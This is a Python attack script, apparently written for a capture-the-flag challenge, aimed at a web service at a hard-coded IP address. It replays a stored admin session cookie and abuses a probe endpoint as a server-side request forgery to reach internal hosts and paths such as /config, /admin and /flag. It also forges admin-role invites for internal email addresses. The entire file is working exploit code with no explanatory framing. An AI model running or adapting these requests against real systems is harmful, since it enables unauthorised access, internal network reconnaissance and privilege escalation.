import sys,time,json,urllib.request,urllib.error,base64
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe, token
from invite_client import make_invite, post
B="http://20.207.193.56:8796"
ADMIN=open('/home/thinh/ctf/bypassctf/scratch/72/admin_token.txt').read().strip()
def raw(method, path, data=None, cookie=ADMIN, headers=None):
    hdr={"Cookie":"ct_session="+cookie} if cookie else {}
    if headers: hdr.update(headers)
    body=None
    if data is not None:
        hdr["Content-Type"]="application/json"; body=json.dumps(data).encode()
    req=urllib.request.Request(B+path, data=body, headers=hdr, method=method)
    try:
        with urllib.request.urlopen(req, timeout=12) as r: return r.status, dict(r.headers), r.read(400)
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read(400)
    except Exception as e: return -1, {}, str(e)[:100].encode()
print("== OPTIONS /dashboard ==", flush=True)
st,h,b=raw("OPTIONS","/dashboard"); print(st, h.get("Allow"), b[:100], flush=True); time.sleep(0.7)
print("== POST /dashboard with admin ==", flush=True)
st,h,b=raw("POST","/dashboard",{"action":"enter","room":"decisions"}); print(st, b[:200], flush=True); time.sleep(0.7)
print("== POST / with admin ==", flush=True)
st,h,b=raw("POST","/",{"room":"decisions"}); print(st, b[:200], flush=True); time.sleep(0.7)
print("== probe headers dump with admin ==", flush=True)
req=urllib.request.Request(B+"/api/probe", data=json.dumps({"url":"http://orchestrator:9000/config"}).encode(),
    headers={"Content-Type":"application/json","Cookie":"ct_session="+ADMIN})
try:
    with urllib.request.urlopen(req, timeout=12) as r: print("hdr", dict(r.headers), flush=True)
except urllib.error.HTTPError as e: print("err", e.code, dict(e.headers), flush=True)
time.sleep(0.8)
print("== Host differential orchestrator 127.1 vs orchestrator ==", flush=True)
for p in ["/room","/decisions","/backoffice","/admin","/config","/flag"]:
    st1,b1=probe("http://127.1:9000"+p, ADMIN); time.sleep(0.7)
    st2,b2=probe("http://orchestrator:9000"+p, ADMIN); time.sleep(0.7)
    print("HOSTDIFF",p,"127.1",st1,b1[:80],"vs orch",st2,b2[:80], "SAME" if b1==b2 else "DIFF", flush=True)
print("== internal-email admin invite ==", flush=True)
for em in ["admin@continuum.local","staff@continuum.local","board@continuum.local"]:
    p={"email":em,"role":"admin","scope":"backoffice","exp":int(time.time())+3600}
    st,h,body=post(make_invite(p)); print("invite",em,st,body[:80],flush=True); time.sleep(0.8)
print("DONE")
